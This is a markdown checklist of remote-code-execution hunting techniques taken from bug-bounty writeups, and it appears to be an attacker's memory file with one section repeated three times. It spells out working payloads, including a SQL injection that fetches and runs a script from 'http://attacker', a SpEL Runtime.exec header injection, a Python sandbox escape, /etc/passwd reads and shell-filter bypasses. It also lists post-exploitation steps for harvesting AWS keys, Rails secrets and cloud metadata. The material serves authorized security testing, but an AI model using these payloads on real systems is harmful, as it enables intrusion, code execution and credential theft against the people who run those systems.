# rce


## Checklist additions from writeups corpus — 2026-11-05

> Distilled from writeups corpus — 2026-11-05 (source: devanshbatham/Awesome-Bugbounty-Writeups, 166 hydrated)

## RCE hunt checklist (add to memory/targets/rce.md)

- [ ] For every base64/opaque param, decode and look for Java serialization magic (`rO0AB`) or Python pickle (`\x80\x04`).
- [ ] For every SSTI-candidate sink: run the engine-triage probe set before claiming 'not vulnerable'.
- [ ] For every file-upload: test the full exec-extension matrix, not just `.php`.
- [ ] For every 403 on an admin / internal endpoint: cycle through the 12 IP-allowlist bypass headers with `127.0.0.1`.
- [ ] For every shell: enumerate cloud metadata (EC2+IMDSv2, ECS, GCP, Azure, Alibaba) — the right one depends on the env-var set.
- [ ] For every panel found on a non-standard port (full TCP scan, not top-1000): check for Solr, Jenkins, Marathon, Elasticsearch, Kibana, Grafana, Airflow, Spark, Rundeck, Hadoop YARN, Jupyter, Zeppelin, Docker API 2375, Kubernetes API 10250/10255, Consul 8500, etcd 2379.
- [ ] For every custom-scheme URL handler desktop app (`app://`): test path-traversal filepath params + bundle execution.
- [ ] For every self-hosted vendor agent calling home over HTTPS: grep for VERIFYPEER=false / verify=False / rejectUnauthorized:false — a MiTM-capable attacker pivot.
- [ ] For every Rack/Rails 500 page in prod: pull action_dispatch.secret_token / secret_key_base and generate a forged signed cookie.
- [ ] For every online IDE / notebook / low-code sandbox: command palette (ctrl+shift+p), menu bar, keyboard shortcuts for hidden run actions; don't give up on the stripped UI.
- [ ] For every WAF-blocked single-quote RCE payload: try chunked transfer-encoding, multipart boundary confusion, parameter pollution, URL-decode 2x variants.

## Additions from ProjectDiscovery Neo 22 zero-days (2026-03) + Intigriti 31 tips (2026-01)

- [ ] **Python exec() with __builtins__ allowlist:** If `__import__` is in the allowlist, the
  sandbox is broken — `__import__('os').system('id')` escapes. Check any hooks/callback/plugin
  parameter that feeds exec/eval. (CVE-2026-26216, Crawl4AI, CVSS 9.8)
- [ ] **XPath 3.0 file read:** If the app uses XPath with XPath3Parser, test `unparsed-text()`
  to read arbitrary files: `xpath:unparsed-text('file:///etc/passwd')`. No function denylist =
  arbitrary file read. (CVE-2026-29039, changedetection.io)
- [ ] **Zip Slip on import endpoints:** Any unauthenticated `/import` or `/upload` that calls
  `zipfile.extractall()` without path validation — craft ZIP with `../` member paths to overwrite
  Python modules for RCE on next import. (CVE-2026-29065, changedetection.io)
- [ ] **H5P import RCE:** Chamilo LMS and similar platforms allowing H5P content import — test
  for authenticated RCE via crafted H5P packages. (CVE-2026-30875)
- [ ] **WebSocket shell injection:** Any WebSocket endpoint that writes user input to a PTY
  without sanitization — test for command injection in shell commands. (CVE-2026-31861/31975)
- [ ] **Malicious PDFs for SSRF/XSS/RCE:** Generate PDFs with callback URLs and upload to test
  for server-side PDF processing. ABCpdf, wkhtmltopdf, Puppeteer — all candidates.
- [ ] **Magic bytes file upload bypass:** Prepend valid file signature (PNG header) to payload +
  double extensions + Content-Type changes to bypass weak content checks.

## Checklist additions from writeups corpus -- 2026-11-05

> Distilled from writeups corpus -- 2026-11-05 (source: devanshbatham/Awesome-Bugbounty-Writeups, 166 hydrated)

## RCE hunt checklist (add to memory/targets/rce.md)

- [ ] For every base64/opaque param, decode and look for Java serialization magic (`rO0AB`) or Python pickle (`\x80\x04`).
- [ ] For every SSTI-candidate sink: run the engine-triage probe set before claiming 'not vulnerable'.
- [ ] For every file-upload: test the full exec-extension matrix, not just `.php`.
- [ ] For every 403 on an admin / internal endpoint: cycle through the 12 IP-allowlist bypass headers with `127.0.0.1`.
- [ ] For every shell: enumerate cloud metadata (EC2+IMDSv2, ECS, GCP, Azure, Alibaba) — the right one depends on the env-var set.
- [ ] For every panel found on a non-standard port (full TCP scan, not top-1000): check for Solr, Jenkins, Marathon, Elasticsearch, Kibana, Grafana, Airflow, Spark, Rundeck, Hadoop YARN, Jupyter, Zeppelin, Docker API 2375, Kubernetes API 10250/10255, Consul 8500, etcd 2379.
- [ ] For every custom-scheme URL handler desktop app (`app://`): test path-traversal filepath params + bundle execution.
- [ ] For every self-hosted vendor agent calling home over HTTPS: grep for VERIFYPEER=false / verify=False / rejectUnauthorized:false — a MiTM-capable attacker pivot.
- [ ] For every Rack/Rails 500 page in prod: pull action_dispatch.secret_token / secret_key_base and generate a forged signed cookie.
- [ ] For every online IDE / notebook / low-code sandbox: command palette (ctrl+shift+p), menu bar, keyboard shortcuts for hidden run actions; don't give up on the stripped UI.
- [ ] For every WAF-blocked single-quote RCE payload: try chunked transfer-encoding, multipart boundary confusion, parameter pollution, URL-decode 2x variants.

## Additions distilled from skills2 + writeups corpus -- 2026-11-09

> Source: `skills2/hunt-rce/SKILL.md` (87 reports), `skills2/Rce/Rce.md`, writeups/index.md grep (remote-code-execution* corpus, 40+ titles).

### #1 silent failure mode: Content-Type mismatch on command injection
If the target page has an HTML `<form method="POST">`, use form-encoding (`application/x-www-form-urlencoded`); if the path is `/api/...` or the response is JSON, use `application/json`. Sending JSON to a form-reading endpoint (`request.form['host']`) gets you a plausible 200 with NO injection and no error — a silent false negative, not a "not vulnerable" result. Command-injection operators in order of real-world prevalence: `value;id` (most common) · `value|id` · `value&&id` · `value$(id)` · `` value`id` ``.

### Chain composition model — every modern RCE = (bytes land) + (bytes get interpreted)
Hunt the delivery primitive (SSRF, SQLi, upload, prototype-pollution, ViewState, XXE) separately from the exec gadget (lambda invoke, `COPY FROM PROGRAM`, webshell handler, `child_process.spawn`, deserializer gadget, `expect://`). "Could lead to RCE" without naming both halves is Low/Medium, not Critical. Six concrete chain shapes worth memorizing:
1. **SSRF → IMDSv1 → leaked IAM role → Lambda invoke** (Capital One pattern — $80M penalty, 106M records).
2. **SQLi → `COPY FROM PROGRAM`** on Postgres when the DB user has `pg_read_server_files`/`COPY` privileges (common on managed RDS/Cloud SQL "admin" DBs): `'; COPY users FROM PROGRAM 'curl http://attacker/x.sh | bash'; --`.
3. **Image upload + path-traversal filename + misconfigured MIME serving** → webshell written outside the upload dir with a valid magic-byte prefix.
4. **Prototype pollution → lodash/mongoose gadget** → polluted `Object.prototype` reaches `child_process.spawn` or `vm.runInThisContext` (lodash.merge CVE-2018-16487 / CVE-2019-10744 / CVE-2020-8203 family).
5. **Unencrypted ViewState (`__VIEWSTATEENCRYPTED=""`) + recovered `<machineKey>`** → `ysoserial.net --plugin=ViewState` forged gadget → RCE as the AppPool identity (ToolShell class, CVE-2025-53770/53771).
6. **XXE + PHP `expect://` stream wrapper** → direct RCE on legacy PHP with the `expect` extension loaded.

### Specific named techniques worth a dedicated probe
- **Spring Cloud Function SpEL injection (CVE-2022-22963)**: unauthenticated header-based RCE on `/functionRouter` via `spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})` — use the array form of `.exec()` to dodge shell-quoting issues.
- **Apache alias path traversal (CVE-2021-41773/CVE-2021-42013)**: the SAME traversal primitive is file-read-only on a non-CGI alias (`/icons/`) but full RCE on a CGI-enabled alias (`/cgi-bin/`) — always re-probe every visible alias once one shows traversal.
- **Jenkins/args4j `@`-file expansion (CVE-2024-23897 family)**: any Java CLI built on args4j with default `expandAtFiles=true`, exposed over HTTP, turns argument-echo error messages into an arbitrary file-read primitive — `java -jar jenkins-cli.jar -s http://target:8080/ -http connect-node @/etc/passwd` echoes the whole file back as "no such agent" errors. Crown-jewel post-read targets: `secret.key`, `secrets/master.key`, `credentials.xml`.
- **Dependency confusion**: grep JS bundles / public repos for internal unscoped package names (`@internal/*` referenced but not registered publicly), register the higher version on the public registry with a postinstall canary callback — confirms when CI/build-farm `npm install` fires it.
- **SnakeYAML/Ruby-YAML gadget RCE**: any endpoint accepting `Content-Type: application/yaml` with `!!javax.script.ScriptEngineManager` (Java/SnakeYAML) or `!ruby/object:Gem::Installer` (Ruby) unsafe-load gadgets.
- **Shell-metacharacter-filter bypasses**: `$IFS` instead of space, `{cat,/etc/passwd}` brace-expansion, `$'\x63\x61\x74'` hex-encoded, newline injection (`\n`) when semicolons are specifically blocked.

### Real-impact anchor cases (writeups/index.md remote-code-execution* slugs)
`remote-code-execution-rce-abusing-imagemagick-to-obtain-rce`, `remote-code-execution-rce-exploting-imagemagick-to-get-rce-on-hackerone`, `remote-code-execution-exploiting-imagemagick-to-get-rce-on-polyvore-yahoo-acquis` — three independent ImageMagick RCE chains across different targets, confirms the class is reliably reproducible, not a one-off. `remote-code-execution-how-i-chained-4-vulnerabilities-on-github-enterprise-from` — SSRF-execution-chain to RCE, direct precedent for the Chain-1 shape above. `remote-code-execution-java-deserialization-in-manager.paypal.com` and `remote-code-execution-rce-dell-kace-k1000-remote-code-execution` — Java deserialization RCE precedents. `remote-code-execution-jdwp-remote-code-execution-in-paypal` — full-range TCP scan found an exposed JDWP debug port (send the 14-byte JDWP-Handshake, identical reply = debug port live) → direct RCE, no other primitive needed.

## Checklist additions distilled from writeups corpus -- 2026-11-05 -- ngalongc-bug-bounty-reference

> Distilled from writeups corpus -- 2026-11-05 (source: ngalongc-bug-bounty-reference)

Add to memory/targets/rce.md checklist: (a) 'For every localhost-bound port the target desktop/dev tool exposes (JetBrains 63342, Chrome DevTools 9222, Node 9229, Docker 2375, kubelet 10250, Insomnia 8307), test from a cross-origin page with credentials included + encoded-slash path traversal + any "open-project / load-file" API.' (b) 'For every Node.js app with reflected eval-smell (SyntaxError on `\`, difference between single-value and array-value for same key), test the qs-array type-juggling bypass for string-only sanitizers.' (c) 'Full-range TCP scan for JDWP (send 14-byte JDWP-Handshake, look for identical reply) before concluding no debug surface.' (d) 'For every backend-binary wrapper endpoint, confirm exec-sink by tool-usage help-text leak before concluding not vulnerable (ladder: bare quote -> ; chain -> argv-injection -> binary-specific flags).' (e) 'For every shared-hosting / CI git-clone / checkout UI, inject ; `` $() | into the folder/destination/branch/url fields; also test git-native arg-injection (--upload-pack, -c core.sshCommand).' (f) 'For every blind RCE candidate where HTTP/HTTPS/wget/curl do not confirm, retry with nslookup/dig/Resolve-DnsName (DNS almost always escapes).' (g) 'For every ImageMagick/GraphicsMagick upload surface, run the decoder-lockdown audit (one 20-byte stub per rare coder) before concluding ImageTragick is patched.' (h) 'Post-RCE: inventory pre-existing webshells (uploader.php, d.php, *.inc.orig credential-proxy patterns), cronjobs, authorized_keys — strengthens severity report and does not count as exceeding scope.' (i) 'For every leaked Rails secret_token/secret_key_base (GitHub, 500-page, config leak, etc.), forge cookie with Marshal-serialized DeprecatedInstanceVariableProxy+ERB gadget; verify serializer is Marshal (Rails <5 default) before concluding not vulnerable.' (j) 'After landing RCE on EC2-hosted app, grep AWS keys from /etc /opt /var/www /home then enumerate S3 buckets AND their older revisions — devops leaves stale credentials in versioned deploy archives.'

## Checklist additions distilled from writeups corpus -- 2026-11-05 -- devanshbatham-awesome-bugbounty-writeups

> Distilled from writeups corpus -- 2026-11-05 (source: devanshbatham-awesome-bugbounty-writeups)

## RCE hunt checklist (add to memory/targets/rce.md)

- [ ] For every base64/opaque param, decode and look for Java serialization magic (`rO0AB`) or Python pickle (`\x80\x04`).
- [ ] For every SSTI-candidate sink: run the engine-triage probe set before claiming 'not vulnerable'.
- [ ] For every file-upload: test the full exec-extension matrix, not just `.php`.
- [ ] For every 403 on an admin / internal endpoint: cycle through the 12 IP-allowlist bypass headers with `127.0.0.1`.
- [ ] For every shell: enumerate cloud metadata (EC2+IMDSv2, ECS, GCP, Azure, Alibaba) — the right one depends on the env-var set.
- [ ] For every panel found on a non-standard port (full TCP scan, not top-1000): check for Solr, Jenkins, Marathon, Elasticsearch, Kibana, Grafana, Airflow, Spark, Rundeck, Hadoop YARN, Jupyter, Zeppelin, Docker API 2375, Kubernetes API 10250/10255, Consul 8500, etcd 2379.
- [ ] For every custom-scheme URL handler desktop app (`app://`): test path-traversal filepath params + bundle execution.
- [ ] For every self-hosted vendor agent calling home over HTTPS: grep for VERIFYPEER=false / verify=False / rejectUnauthorized:false — a MiTM-capable attacker pivot.
- [ ] For every Rack/Rails 500 page in prod: pull action_dispatch.secret_token / secret_key_base and generate a forged signed cookie.
- [ ] For every online IDE / notebook / low-code sandbox: command palette (ctrl+shift+p), menu bar, keyboard shortcuts for hidden run actions; don't give up on the stripped UI.
- [ ] For every WAF-blocked single-quote RCE payload: try chunked transfer-encoding, multipart boundary confusion, parameter pollution, URL-decode 2x variants.
